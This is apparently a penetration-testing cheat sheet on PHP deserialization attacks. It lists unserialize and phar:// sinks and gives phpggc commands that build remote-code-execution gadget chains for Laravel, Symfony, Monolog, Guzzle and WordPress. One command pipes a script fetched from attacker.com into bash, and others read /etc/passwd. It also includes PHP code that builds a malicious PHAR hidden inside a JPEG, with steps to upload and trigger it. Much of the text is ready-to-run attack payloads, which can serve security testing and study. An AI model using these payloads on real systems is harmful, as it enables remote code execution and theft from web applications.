# PHP Deserialization

`unserialize()` instantiates objects and can invoke `__wakeup` or `__unserialize`
during reconstruction; gadget chains may subsequently use `__destruct` or
`__toString`. On PHP before 8.0, loading a PHAR archive through `phar://` can
deserialize metadata without an explicit `unserialize()` call.

### Identifying Sinks

```php
// Direct unserialize
$obj = unserialize($userInput);

// PHP before 8.0: file operations that load a PHAR can deserialize its metadata
file_exists("phar://uploads/avatar.jpg");
is_dir("phar://" . $userControlledPath);
// Triggering functions: file_exists, is_dir, is_file, file_get_contents,
// fopen, fileatime, filectime, filemtime, filesize, copy, rename, unlink,
// stat, lstat, getimagesize, exif_read_data, hash_file, md5_file, sha1_file
```

### phpggc Gadget Chains

```bash
phpggc -l  # List all available chains

# Laravel RCE -- PendingBroadcast + Dispatcher, works 5.5 through 9.x
phpggc Laravel/RCE1 system 'id' -b        # -b = base64
phpggc Laravel/RCE10 system 'cat /etc/passwd' -s  # -s = serialized

# Symfony RCE -- targets process component
phpggc Symfony/RCE4 exec 'curl http://attacker.com/s.sh|bash' -b
# Monolog RCE -- present in most Composer projects
phpggc Monolog/RCE1 system 'whoami' -b
# Guzzle / WordPress chains
phpggc Guzzle/RCE1 system 'id' -b
phpggc WordPress/RCE1 system 'id' -b

# PHAR output instead of raw serialized data
phpggc Laravel/RCE1 system 'id' -p phar -o exploit.phar
# PHAR polyglot disguised as JPEG
phpggc Laravel/RCE1 system 'id' -p phar -pp header.jpg -o exploit.jpg
```

### phar:// Exploitation

On PHP before 8.0, a file operation that loads an attacker-controlled PHAR through
`phar://` can deserialize the archive's metadata. The application must also have
an available gadget class for object instantiation to reach an exploitable sink.

PHP 8.0 removed automatic metadata deserialization from ordinary file operations.
On PHP 8+, look for an explicit `Phar::getMetadata()` or
`PharFileInfo::getMetadata()` call and inspect its `allowed_classes` options.
A file-operation sink alone is insufficient. See the
[PHP 8.0 migration notes](https://www.php.net/manual/en/migration80.incompatible.php#migration80.incompatible.phar).

```php
// Build a malicious PHAR (php.ini: phar.readonly = 0)
$phar = new Phar('exploit.phar');
$phar->startBuffering();
$phar->addFromString('test.txt', 'test');
$object = new VulnerableClass();
$object->command = 'id';
$phar->setMetadata($object);
$phar->stopBuffering();

// Create a polyglot by prepending a JPEG header
$jpegHeader = file_get_contents('legitimate.jpg');
file_put_contents('exploit.jpg', $jpegHeader . file_get_contents('exploit.phar'));
```

On PHP before 8.0, upload the polyglot as an image, then trigger a file operation referencing
`phar://uploads/exploit.jpg/test.txt`.

---
